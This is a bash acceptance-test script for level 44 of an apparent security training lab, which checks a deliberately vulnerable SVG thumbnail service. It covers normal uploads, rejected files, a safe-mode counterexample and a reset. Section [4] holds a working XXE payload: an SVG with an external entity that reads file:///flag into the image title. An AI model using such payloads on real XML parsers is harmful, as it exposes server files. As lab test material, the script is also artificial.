#!/usr/bin/env bash
# 第 44 关验收：正常 SVG 尺寸 / 预期链（外部实体展开读文件）/ 安全模式反例 / 无剧透 / 重置
set -uo pipefail
HERE="$(cd "$(dirname "${BASH_SOURCE[0]}")/.." && pwd)"
source "$HERE/../../../..//infra/lib.sh"
lab_begin "$HERE" 8144

echo "== 第 44 关 · Lantern Cloud 缩略图生成 =="
lab_down; lab_up; lab_wait /healthz

printf '\n[1] 正常业务\n'
cat > "$TMP/normal.svg" <<'SVG'
<svg xmlns="http://www.w3.org/2000/svg" width="320" height="180">
  <title>秋季新品</title>
  <rect width="320" height="180" fill="#0c5582"/>
</svg>
SVG
redir=$(curl -sS -o /dev/null -w '%{redirect_url}' -F "image=@$TMP/normal.svg;type=image/svg+xml;filename=normal.svg" "$BASE/api/thumb" || true)
assert_contains "$redir" "thumb/img-1001" "正常 SVG 上传成功并生成记录"
page=$(curl -sS "$BASE/thumb/img-1001")
assert_contains "$page" "320" "详情页显示宽度"
assert_contains "$page" "180" "详情页显示高度"
assert_contains "$page" "秋季新品" "详情页显示 SVG 标题"
assert_contains "$(curl -sS "$BASE/")" "normal.svg" "列表出现上传的 SVG"
assert_contains "$(curl -sS "$BASE/raw/img-1001")" "秋季新品" "原图可访问"

printf '\n[2] 反例\n'
printf 'just notes\n' > "$TMP/notes.txt"
redir=$(curl -sS -o /dev/null -w '%{redirect_url}' -F "image=@$TMP/notes.txt;type=text/plain;filename=notes.txt" "$BASE/api/thumb" || true)
assert_contains "$redir" "error=type" "非图片类型被拒绝"
assert_not_contains "$(curl -sS "$BASE/")" "notes.txt" "被拒绝的文件没有进入列表"

cat > "$TMP/plain.svg" <<'SVG'
<svg xmlns="http://www.w3.org/2000/svg" width="10" height="10"><title>plain</title></svg>
SVG
redir=$(curl -sS -o /dev/null -w '%{redirect_url}' -F "image=@$TMP/plain.svg;type=image/svg+xml;filename=plain.svg" "$BASE/api/thumb" || true)
assert_contains "$redir" "thumb/img-1002" "普通 SVG 在没有实体时正常处理"
assert_not_contains "$(curl -sS "$BASE/thumb/img-1002")" "$FLAG" "普通 SVG 不返回目标内容"

printf '\n[3] 无剧透（预期链之前）\n'
lab_spoiler / /thumb/img-1001 /_lantern/assets/lantern.css

printf '\n[4] 预期链：SVG 外部实体展开\n'
cat > "$TMP/xxe.svg" <<'SVG'
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE svg [ <!ENTITY xxe SYSTEM "file:///flag"> ]>
<svg xmlns="http://www.w3.org/2000/svg" width="64" height="64">
  <title>&xxe;</title>
</svg>
SVG
redir=$(curl -sS -o /dev/null -w '%{redirect_url}' -F "image=@$TMP/xxe.svg;type=image/svg+xml;filename=season.svg" "$BASE/api/thumb" || true)
assert_contains "$redir" "thumb/img-1003" "带外部实体的 SVG 上传成功"
page=$(curl -sS "$BASE/thumb/img-1003")
assert_contains "$page" "$FLAG" "详情页标题展开外部实体并返回目标内容"
assert_contains "$page" "64" "尺寸字段仍正常解析"

printf '\n[5] 安全模式反例\n'
redir=$(curl -sS -o /dev/null -w '%{redirect_url}' -F "image=@$TMP/xxe.svg;type=image/svg+xml;filename=season-safe.svg" "$BASE/api/thumb?safe=1" || true)
assert_contains "$redir" "thumb/img-1004" "安全模式仍接收图片"
safe_page=$(curl -sS "$BASE/thumb/img-1004")
assert_not_contains "$safe_page" "$FLAG" "安全模式不展开外部实体"
assert_contains "$safe_page" "xxe" "安全模式保留实体引用文本"

printf '\n[6] 重置\n'
lab_reset; lab_wait /healthz
assert_contains "$(curl -sS "$BASE/")" "还没有上传图片" "重置后列表归零"
redir=$(curl -sS -o /dev/null -w '%{redirect_url}' -F "image=@$TMP/normal.svg;type=image/svg+xml;filename=again.svg" "$BASE/api/thumb" || true)
assert_contains "$redir" "thumb/img-1001" "重置后正常上传仍然成立"

lab_finish
